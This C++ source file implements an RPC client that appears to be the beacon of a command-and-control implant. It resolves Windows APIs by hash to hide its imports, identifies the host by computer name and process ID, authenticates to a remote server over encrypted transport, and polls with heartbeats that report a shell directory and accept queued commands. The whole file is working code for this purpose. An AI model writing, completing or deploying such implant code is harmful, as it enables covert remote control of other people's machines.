#include "pch.h"
#include "rpc_session_client.h"

#include <stdlib.h>

#include <memory>
#include <optional>
#include <string>
#include <utility>

#include "api_resolver.h"
#include "async_command_protocol.h"
#include "diag_log.h"
#include "message.h"
#include "transport_config.h"
#include "transport_crypto.h"

extern "C" void __RPC_USER midl_user_free(void* ptr);

namespace {

RPC_STATUS PerformRpcCall(
    RPC_BINDING_HANDLE binding,
    const char* input,
    unsigned char** output) {
    RPC_STATUS status = RPC_S_OK;
    RpcTryExcept {
        JsonCall(
            binding,
            reinterpret_cast<unsigned char*>(
                const_cast<char*>(input)),
            output);
    }
    RpcExcept(EXCEPTION_EXECUTE_HANDLER) {
        status = RpcExceptionCode();
    }
    RpcEndExcept
    return status;
}

struct RpcReply {
    RPC_STATUS status;
    std::optional<std::string> json;
};

RpcReply Call(RPC_BINDING_HANDLE binding, const std::string& json) {
    const std::string envelope =
        transportcrypto::EncodeTransportMessage(json);
    if (envelope.empty()) {
        return {RPC_S_INTERNAL_ERROR, std::nullopt};
    }

    unsigned char* response = nullptr;
    const RPC_STATUS status =
        PerformRpcCall(binding, envelope.c_str(), &response);
    const std::unique_ptr<unsigned char, decltype(&midl_user_free)> memory(
        response,
        midl_user_free);

    std::string decoded;
    if (status == RPC_S_OK &&
        response != nullptr &&
        transportcrypto::DecodeTransportMessage(
            reinterpret_cast<char*>(response),
            decoded)) {
        return {status, std::move(decoded)};
    }
    return {status, std::nullopt};
}

std::string BuildClientId() {
    const auto getComputerNameA =
        rpc::api::Resolve<decltype(&GetComputerNameA)>(
            rpc::api::H_GetComputerNameA);
    const auto getCurrentProcessId =
        rpc::api::Resolve<decltype(&GetCurrentProcessId)>(
            rpc::api::H_GetCurrentProcessId);
    if (getComputerNameA == nullptr || getCurrentProcessId == nullptr) {
        return {};
    }

    char computerName[MAX_COMPUTERNAME_LENGTH + 1] = {};
    DWORD size = sizeof(computerName);
    getComputerNameA(computerName, &size);
    return std::string(computerName) + "_" +
        std::to_string(getCurrentProcessId());
}

}  // namespace

RpcSessionClient::RpcSessionClient(
    const RpcClientConfig& config,
    AsyncCommandExecutor& executor)
    : commandTask_(executor),
      clientId_(BuildClientId()),
      config_(config) {
    const auto rpcStringBindingComposeW =
        rpc::api::Resolve<decltype(&RpcStringBindingComposeW)>(
            rpc::api::H_RpcStringBindingComposeW);
    const auto rpcBindingFromStringBindingW =
        rpc::api::Resolve<decltype(&RpcBindingFromStringBindingW)>(
            rpc::api::H_RpcBindingFromStringBindingW);
    const auto rpcBindingSetOption =
        rpc::api::Resolve<decltype(&RpcBindingSetOption)>(
            rpc::api::H_RpcBindingSetOption);
    const auto rpcBindingFree =
        rpc::api::Resolve<decltype(&RpcBindingFree)>(
            rpc::api::H_RpcBindingFree);
    const auto rpcStringFreeW =
        rpc::api::Resolve<decltype(&RpcStringFreeW)>(
            rpc::api::H_RpcStringFreeW);
    if (rpcStringBindingComposeW == nullptr ||
        rpcBindingFromStringBindingW == nullptr ||
        rpcBindingSetOption == nullptr ||
        rpcBindingFree == nullptr ||
        rpcStringFreeW == nullptr) {
        return;
    }

    RPC_WSTR stringBinding = nullptr;
    const RPC_STATUS status = rpcStringBindingComposeW(
        nullptr,
        reinterpret_cast<RPC_WSTR>(
            const_cast<wchar_t*>(rpcconfig::kProtocolW)),
        reinterpret_cast<RPC_WSTR>(
            const_cast<wchar_t*>(config_.serverAddress)),
        reinterpret_cast<RPC_WSTR>(
            const_cast<wchar_t*>(config_.endpoint)),
        nullptr,
        &stringBinding);
    if (status != RPC_S_OK) {
        return;
    }

    if (rpcBindingFromStringBindingW(stringBinding, &binding_) != RPC_S_OK) {
        binding_ = nullptr;
    } else if (rpcBindingSetOption(
                   binding_,
                   RPC_C_OPT_CALL_TIMEOUT,
                   rpcconfig::kRpcResponseTimeoutMs) != RPC_S_OK) {
        rpcBindingFree(&binding_);
    }

    rpcStringFreeW(&stringBinding);
}

RpcSessionClient::~RpcSessionClient() {
    if (binding_ != nullptr) {
        const auto rpcBindingFree =
            rpc::api::Resolve<decltype(&RpcBindingFree)>(
                rpc::api::H_RpcBindingFree);
        if (rpcBindingFree != nullptr) {
            rpcBindingFree(&binding_);
        }
    }
}

bool RpcSessionClient::Open() {
    return binding_ != nullptr;
}

bool RpcSessionClient::Authenticate() {
    if (binding_ == nullptr) {
        return false;
    }

    const auto reply = Call(
        binding_,
        async_command_protocol::EncodeAuthenticationRequest(
            clientId_,
            rpcconfig::AuthToken()));
    const bool authenticated =
        reply.json &&
        async_command_protocol::DecodeResponseStatus(*reply.json) ==
            async_command_protocol::ResponseStatus::Success;

    if (!authenticated) {
        DEBUG_OUTPUT(
            "[AGENT] Auth failed; status=0x",
            static_cast<unsigned int>(reply.status),
            '\n');
    }
    return authenticated;
}

HeartbeatResult RpcSessionClient::Heartbeat() {
    if (binding_ == nullptr) {
        return HeartbeatResult::Retry;
    }

    const auto reply = Call(
        binding_,
        async_command_protocol::EncodeHeartbeatRequest(
            clientId_,
            commandTask_.PendingEvent(),
            commandTask_.ShellDirectory()));
    if (!reply.json) {
        return reply.status == RPC_S_OK
            ? HeartbeatResult::Retry
            : HeartbeatResult::Reauthenticate;
    }

    const auto response =
        async_command_protocol::DecodeHeartbeatResponse(*reply.json);
    if (!response ||
        response->status == async_command_protocol::ResponseStatus::Error) {
        return HeartbeatResult::Retry;
    }
    if (response->status ==
        async_command_protocol::ResponseStatus::Reauthenticate) {
        return HeartbeatResult::Reauthenticate;
    }

    if (response->acknowledgment) {
        commandTask_.Acknowledge(*response->acknowledgment);
    }
    if (response->offer) {
        commandTask_.Offer(*response->offer);
    }
    return HeartbeatResult::Ready;
}

DWORD RpcSessionClient::HeartbeatIntervalMs() const {
    return commandTask_.HasActiveTask()
        ? rpcconfig::kActiveCommandHeartbeatIntervalMs
        : rpcconfig::kHeartbeatIntervalMs;
}

void RpcSessionClient::ResetCommandSession() {
    commandTask_.Reset();
}
